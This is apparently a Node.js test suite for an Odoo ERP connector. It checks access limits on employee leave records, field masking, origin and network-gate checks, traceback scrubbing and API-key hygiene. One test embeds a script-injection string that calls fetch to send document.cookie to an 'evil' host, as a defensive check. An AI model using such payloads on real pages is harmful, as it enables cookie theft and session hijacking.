// H16 connector + page transport + json2 stub. The in-page expression really runs
// (node:vm with a fake `location` and `fetch`), against a tiny fake Odoo with two
// employees' leaves. No network, no Chrome.

import { test } from 'node:test';
import assert from 'node:assert/strict';
import vm from 'node:vm';

import { createOdooConnector, checkOdooConfig, loadOdooConfig, loadAllowlist } from '../lib/connectors/odoo.mjs';
import { callKwInPage, sessionInfoInPage, erpOrigin, buildPageExpression } from '../lib/connectors/odoo-page.mjs';
import { createJson2Transport } from '../lib/connectors/odoo-json2.mjs';
import { validateRead, checkAllowlist } from '../lib/connectors/odoo-policy.mjs';

const ORIGIN = 'https://erp.example.com';
const CONFIG = { host: 'erp.example.com', db: null, transport: 'page' };
const AL = checkAllowlist({
  version: 1,
  models: {
    'stock.quant': { fields: { product_id: { rel: 'product.product' }, quantity: {} } },
    'product.product': { name_search: true, fields: { name: {}, default_code: {}, list_price: { sensitive: true } } },
    'hr.leave': {
      forced_domain: [['employee_id.user_id', '=', { $uid: true }]],
      fields: { employee_id: { sensitive: true }, state: { sensitive: true }, number_of_days: { sensitive: true } },
    },
  },
});

// ---------------------------------------------------------------- fake Odoo

const EMPLOYEES = { 501: { user_id: 7 }, 502: { user_id: 8 } };
const DATA = {
  'hr.leave': [
    { id: 11, employee_id: [501, 'Ana Ruiz'], state: 'validate', number_of_days: 2 },
    { id: 12, employee_id: [502, 'Ben Ode'], state: 'confirm', number_of_days: 5 },
  ],
  'product.product': [{ id: 4, name: 'Bracket', default_code: 'JH-1042', list_price: 12.5 }],
  'stock.quant': [{ id: 88, product_id: [4, '[JH-1042] Bracket'], quantity: 14 }, { id: 89, product_id: [4, '[JH-1042] Bracket'], quantity: 3 }],
};

function fieldValue(model, rec, path) {
  const [head, sub] = path.split('.');
  const v = rec[head];
  const id = Array.isArray(v) ? v[0] : v;
  if (!sub) return id;
  if (model === 'hr.leave' && head === 'employee_id') return EMPLOYEES[id]?.[sub];
  const relModel = head === 'product_id' ? 'product.product' : null;
  return DATA[relModel]?.find((r) => r.id === id)?.[sub];
}

function evalDomain(model, rec, domain) {
  let i = 0;
  const expr = () => {
    if (i >= domain.length) throw new Error('Invalid domain');
    const t = domain[i++];
    if (t === '&') { const a = expr(); const b = expr(); return a && b; }
    if (t === '|') { const a = expr(); const b = expr(); return a || b; }
    if (t === '!') return !expr();
    const [f, op, val] = t;
    const x = fieldValue(model, rec, f);
    switch (op) {
      case '=': return x === val;
      case '>': return x > val;
      case 'in': return val.includes(x);
      case 'ilike': return String(x).toLowerCase().includes(String(val).toLowerCase());
      default: throw new Error('op');
    }
  };
  let ok = true;
  while (i < domain.length) ok = expr() && ok;
  return ok;
}

function fakeOdoo({ uid = 7, signedIn = true, misbehave = null } = {}) {
  const calls = [];
  async function fetchFn(url, init) {
    const body = JSON.parse(init.body);
    calls.push({ url, body, init });
    const reply = (obj) => ({ ok: true, status: 200, json: async () => obj });
    if (url === '/web/session/get_session_info') {
      if (!signedIn) return reply({ jsonrpc: '2.0', error: { code: 100, message: 'Odoo Session Expired', data: { name: 'odoo.http.SessionExpiredException', debug: 'Traceback /usr/lib/python3/...' } } });
      return reply({ jsonrpc: '2.0', result: { uid, name: 'Ana Ruiz', username: 'ana@example.com', db: 'test', user_context: { tz: 'x' }, server_version: '20' } });
    }
    const m = /^\/web\/dataset\/call_kw\/([\w.]+)\/(\w+)$/.exec(url);
    if (!m) return { ok: false, status: 404, json: async () => ({}) };
    if (misbehave === 'traceback') {
      return reply({ jsonrpc: '2.0', error: { code: 200, message: 'Odoo Server Error', data: { name: 'odoo.exceptions.AccessError', debug: 'Traceback SECRET-PATH' } } });
    }
    const { model, method, kwargs } = body.params;
    const rows = (DATA[model] ?? []).filter((r) => evalDomain(model, r, kwargs.domain ?? []));
    if (method === 'search_count') return reply({ jsonrpc: '2.0', result: rows.length });
    if (method === 'name_search') return reply({ jsonrpc: '2.0', result: rows.filter((r) => r.name.toLowerCase().includes(kwargs.name)).map((r) => [r.id, r.name]) });
    if (method === 'search_read') {
      let out = rows.slice(0, kwargs.limit).map((r) => Object.fromEntries(['id', ...kwargs.fields].filter((f) => f in r).map((f) => [f, r[f]])));
      if (misbehave === 'extra_field') out = out.map((r) => ({ ...r, password: 'x' }));
      return reply({ jsonrpc: '2.0', result: out });
    }
    return reply({ jsonrpc: '2.0', error: { code: 200, data: { name: 'builtins.AttributeError' } } });
  }
  return { fetchFn, calls };
}

/** A CDP session whose Runtime.evaluate really runs the expression in a vm "page". */
function fakeSession({ origin = ORIGIN, odoo = fakeOdoo() } = {}) {
  const sent = [];
  const session = {
    async send(method, params) {
      sent.push({ method, params });
      if (method === 'Page.getFrameTree') return { frameTree: { frame: { id: 'F1' } } };
      if (method === 'Page.createIsolatedWorld') return { executionContextId: 42 };
      if (method === 'Runtime.evaluate') {
        assert.equal(params.contextId, 42, 'evaluates only in the isolated world');
        assert.equal(params.returnByValue, true);
        const ctx = vm.createContext({ location: { origin }, fetch: odoo.fetchFn, AbortSignal, JSON });
        const value = await vm.runInContext(params.expression, ctx);
        return { result: { type: 'object', value: JSON.parse(JSON.stringify(value)) } };
      }
      throw new Error('unexpected CDP ' + method);
    },
  };
  return { session, sent, odoo };
}

function connector({ session, tier = 'paid', touchAgo = 5_000, netgate = true, audits = [], transport, json2 } = {}) {
  const now = 1_800_000_000_000;
  return createOdooConnector({
    transport,
    cdp: session ? { session, netgateAttached: () => netgate } : null,
    config: CONFIG,
    allowlist: AL,
    deps: {
      clock: { now: () => now },
      settings: () => ({ provider: { name: 'openrouter', model: 'anthropic/claude-haiku-5.5', dataTier: tier } }),
      lastTrustedTouchAt: () => (touchAgo === null ? null : now - touchAgo),
      appendAudit: (e) => audits.push(e),
      json2,
    },
  });
}

// ---------------------------------------------------------------- tests

test('read on another employee\'s hr.leave -> empty', async () => {
  const f = fakeSession();
  const audits = [];
  const c = connector({ session: f.session, audits });
  // Visitor is uid 7 (employee 501). Leave 12 belongs to employee 502 (uid 8).
  const r = await c.read({ model: 'hr.leave', method: 'read', ids: [12], fields: ['state'] }, { run: 'r-0000abcd' });
  assert.equal(r.ok, true);
  assert.deepEqual(r.records, []);
  const own = await c.read({ model: 'hr.leave', method: 'read', ids: [11, 12], fields: ['state'] });
  assert.deepEqual(own.records.map((x) => x.id), [11]);
  assert.equal(own.records[0].state, '•••'); // sensitive, masked
  // search_read with a widening "|" still cannot escape the forced domain.
  const wide = await c.read({ model: 'hr.leave', fields: ['state'], domain: ['|', ['id', '=', 11], ['id', '=', 12]] });
  assert.deepEqual(wide.records.map((x) => x.id), [11]);
  const sent = f.odoo.calls.filter((x) => x.url.includes('call_kw')).map((x) => x.body.params);
  assert.ok(sent.every((p) => p.method === 'search_read'), 'read is executed as search_read');
  assert.deepEqual(sent[0].kwargs.domain, ['&', ['employee_id.user_id', '=', 7], ['id', 'in', [12]]]);
  assert.deepEqual(audits[0], { run: 'r-0000abcd', transport: 'page', model: 'hr.leave', method: 'search_read', fields: ['state'], domainFields: ['id'], count: 0, ok: true });
});

test('dangling "|" and sensitive domain fields are refused before any page call', async () => {
  const f = fakeSession();
  const audits = [];
  const c = connector({ session: f.session, audits });
  const a = await c.read({ model: 'hr.leave', fields: ['state'], domain: ['|'] });
  assert.equal(a.ok, false);
  assert.match(a.detail, /dangling/);
  const b = await c.read({ model: 'product.product', fields: ['name'], domain: [['list_price', '>', 1]] });
  assert.equal(b.ok, false);
  assert.equal(f.sent.length, 0, 'the page was never touched');
  assert.equal(audits.length, 2);
  assert.ok(audits.every((e) => e.ok === false));
});

test('stock read: result, masking, truncation, audit has names only', async () => {
  const f = fakeSession();
  const audits = [];
  const c = connector({ session: f.session, audits });
  const r = await c.read({ model: 'stock.quant', fields: ['product_id', 'quantity'], domain: [['product_id.default_code', '=', 'JH-1042']], limit: 2 });
  assert.equal(r.ok, true);
  assert.equal(r.count, 2);
  assert.equal(r.truncated, true);
  assert.deepEqual(r.records[0], { id: 88, product_id: [4, '[JH-1042] Bracket'], quantity: 14 });
  const line = JSON.stringify(audits);
  assert.ok(!line.includes('JH-1042'), 'no domain values in the audit');
  assert.deepEqual(audits[0].domainFields, ['product_id.default_code']);
  const p = await c.read({ model: 'product.product', fields: ['name', 'list_price'] });
  assert.deepEqual(p.records[0], { id: 4, name: 'Bracket', list_price: '•••' });
  assert.deepEqual(p.masked, ['list_price']);
  const n = await c.read({ model: 'stock.quant', count_only: true });
  assert.equal(n.count, 2);
  const ns = await c.read({ model: 'product.product', method: 'name_search', name: 'brack' });
  assert.deepEqual(ns.matches, [[4, 'Bracket']]);
});

test('data tier must be paid (ERP_TIER)', async () => {
  const f = fakeSession();
  const r = await connector({ session: f.session, tier: 'unknown' }).read({ model: 'stock.quant', fields: ['quantity'] });
  assert.equal(r.error, 'ERP_TIER');
  assert.equal(f.sent.length, 0);
});

test('fresh trusted touch within 60 s is required (ERP_NO_FRESH_TOUCH)', async () => {
  for (const touchAgo of [61_000, null, -5_000]) {
    const f = fakeSession();
    const r = await connector({ session: f.session, touchAgo }).read({ model: 'stock.quant', fields: ['quantity'] });
    assert.equal(r.error, 'ERP_NO_FRESH_TOUCH', `touchAgo=${touchAgo}`);
    assert.equal(f.sent.length, 0);
  }
});

test('origin is asserted in the page before any fetch (wrong_origin)', async () => {
  const f = fakeSession({ origin: 'https://evil.example.net' });
  const r = await connector({ session: f.session }).read({ model: 'stock.quant', fields: ['quantity'] });
  assert.equal(r.error, 'wrong_origin');
  assert.equal(f.odoo.calls.length, 0, 'no fetch happened');
  // http lookalike of the right host is wrong too
  const g = fakeSession({ origin: 'http://erp.example.com' });
  assert.equal((await connector({ session: g.session }).read({ model: 'stock.quant', fields: ['quantity'] })).error, 'wrong_origin');
});

test('refuses to run unless netgate is attached', async () => {
  const f = fakeSession();
  const r = await connector({ session: f.session, netgate: false }).read({ model: 'stock.quant', fields: ['quantity'] });
  assert.equal(r.ok, false);
  assert.match(r.detail, /network gate/);
  assert.equal(f.sent.length, 0);
});

test('signed out -> signed_out, Odoo traceback never passed on', async () => {
  const f = fakeSession({ odoo: fakeOdoo({ signedIn: false }) });
  const r = await connector({ session: f.session }).read({ model: 'stock.quant', fields: ['quantity'] });
  assert.equal(r.error, 'signed_out');
  assert.ok(!JSON.stringify(r).includes('Traceback'));
  const g = fakeSession({ odoo: fakeOdoo({ misbehave: 'traceback' }) });
  const audits = [];
  const r2 = await connector({ session: g.session, audits }).read({ model: 'stock.quant', fields: ['quantity'] });
  assert.equal(r2.error, 'access_denied');
  assert.ok(!JSON.stringify(r2).includes('SECRET-PATH'));
  assert.equal(audits[0].ok, false);
});

test('a response with fields that were not requested is bad_response', async () => {
  const f = fakeSession({ odoo: fakeOdoo({ misbehave: 'extra_field' }) });
  const r = await connector({ session: f.session }).read({ model: 'stock.quant', fields: ['quantity'] });
  assert.equal(r.error, 'bad_response');
  assert.ok(!JSON.stringify(r).includes('password'));
});

test('status() reports who is signed in, from get_session_info', async () => {
  const f = fakeSession();
  const s = await connector({ session: f.session }).status();
  assert.deepEqual({ ...s, checkedAt: undefined }, { transport: 'page', signedIn: true, user: 'Ana Ruiz', db: 'test', checkedAt: undefined });
  const g = fakeSession({ odoo: fakeOdoo({ signedIn: false }) });
  assert.equal((await connector({ session: g.session }).status()).signedIn, false);
});

test('page expression: values are JSON arguments, not source text', async () => {
  const evil = "x'); fetch('https://evil/'+document.cookie); ('";
  const expr = buildPageExpression({ kind: 'call_kw', origin: ORIGIN, model: 'a.b', method: 'search_read', args: [], kwargs: { domain: [['name', '=', evil]] } });
  assert.ok(expr.endsWith(')'));
  const seen = [];
  const ctx = vm.createContext({
    location: { origin: ORIGIN }, AbortSignal, JSON,
    fetch: async (url, init) => { seen.push(url); return { ok: true, status: 200, json: async () => ({ result: [] }) }; },
  });
  const v = await vm.runInContext(expr, ctx);
  assert.equal(v.hands, 'ok');
  assert.deepEqual(seen, ['/web/dataset/call_kw/a.b/search_read']);
  // callKwInPage also refuses odd model/method names outright
  const f = fakeSession();
  const r = await callKwInPage(f.session, { model: 'a.b/../x', method: 'search_read', params: {}, context: {} }, { origin: ORIGIN, netgateAttached: () => true });
  assert.equal(r.error, 'not_allowed');
  const si = await sessionInfoInPage(f.session, { origin: ORIGIN, netgateAttached: () => true });
  assert.deepEqual(si.info, { uid: 7, name: 'Ana Ruiz', username: 'ana@example.com', db: 'test' });
});

test('erpOrigin: https host, or an explicit local dev origin only', () => {
  assert.equal(erpOrigin({ host: 'erp.infinitegrp.com' }), 'https://erp.infinitegrp.com');
  assert.equal(erpOrigin({ host: 'erp.infinitegrp.com', devOrigin: 'http://127.0.0.1:8765' }), 'http://127.0.0.1:8765');
  assert.throws(() => erpOrigin({ host: 'erp.infinitegrp.com', devOrigin: 'http://erp.example.com:80' }));
  assert.throws(() => erpOrigin({ host: 'erp.example.com/evil' }));
  assert.throws(() => erpOrigin({ host: 'erp.example.com:8443' }));
  assert.throws(() => checkOdooConfig({ host: 'erp.example.com', transport: 'xmlrpc' }));
  assert.equal(loadOdooConfig().transport, 'page');
  assert.ok(loadAllowlist().models['stock.quant']);
});

test('json2 stub: fixed host, redirect:error, key never in results', async () => {
  const KEY = 'sk-odoo-SECRET-123';
  const reqs = [];
  const mk = (fetchImpl, readKey = async () => ({ state: 'ready', key: KEY })) =>
    createJson2Transport({ config: { host: 'erp.example.com', db: 'test' }, readKey, fetch: fetchImpl });
  const call = validateRead({ model: 'stock.quant', fields: ['quantity'] }, AL).call;

  const t = mk(async (url, init) => { reqs.push({ url, init }); return { ok: true, status: 200, json: async () => [{ id: 1, quantity: 3 }] }; });
  const r = await t.call(call);
  assert.equal(r.ok, true);
  assert.equal(reqs[0].url, 'https://erp.example.com/json/2/stock.quant/search_read');
  assert.equal(reqs[0].init.redirect, 'error');
  assert.equal(reqs[0].init.headers.Authorization, `bearer ${KEY}`);

  const failing = mk(async () => { throw Object.assign(new Error(`connect failed ${KEY}`), { cause: { key: KEY } }); });
  const e = await failing.call(call);
  assert.equal(e.error, 'offline');
  assert.ok(!JSON.stringify(e).includes(KEY));

  assert.equal((await mk(async () => ({ ok: false, status: 404 })).call(call)).error, 'unavailable');
  assert.equal((await mk(async () => ({ ok: false, status: 401 })).call(call)).error, 'access_denied');
  assert.equal((await mk(null, async () => ({ state: 'keyring_locked' })).call(call)).error, 'keyring_locked');
  assert.equal(createJson2Transport({ config: { host: 'erp.example.com', db: null }, readKey: async () => ({}) }).available, false);

  // connector on json2: tier and touch still apply; uid-forced models are refused (no page session).
  const c = connector({ transport: 'json2', json2: t });
  assert.equal((await c.read({ model: 'stock.quant', fields: ['quantity'] })).ok, true);
  assert.equal((await c.read({ model: 'hr.leave', fields: ['state'] })).error, 'signed_out');
});

test('page reads reuse one isolated world per document (no world per read)', async () => {
  const f = fakeSession();
  for (let k = 0; k < 4; k++) assert.equal((await sessionInfoInPage(f.session, { origin: ORIGIN, netgateAttached: () => true })).ok, true);
  assert.equal(f.sent.filter((c) => c.method === 'Page.createIsolatedWorld').length, 1);
});
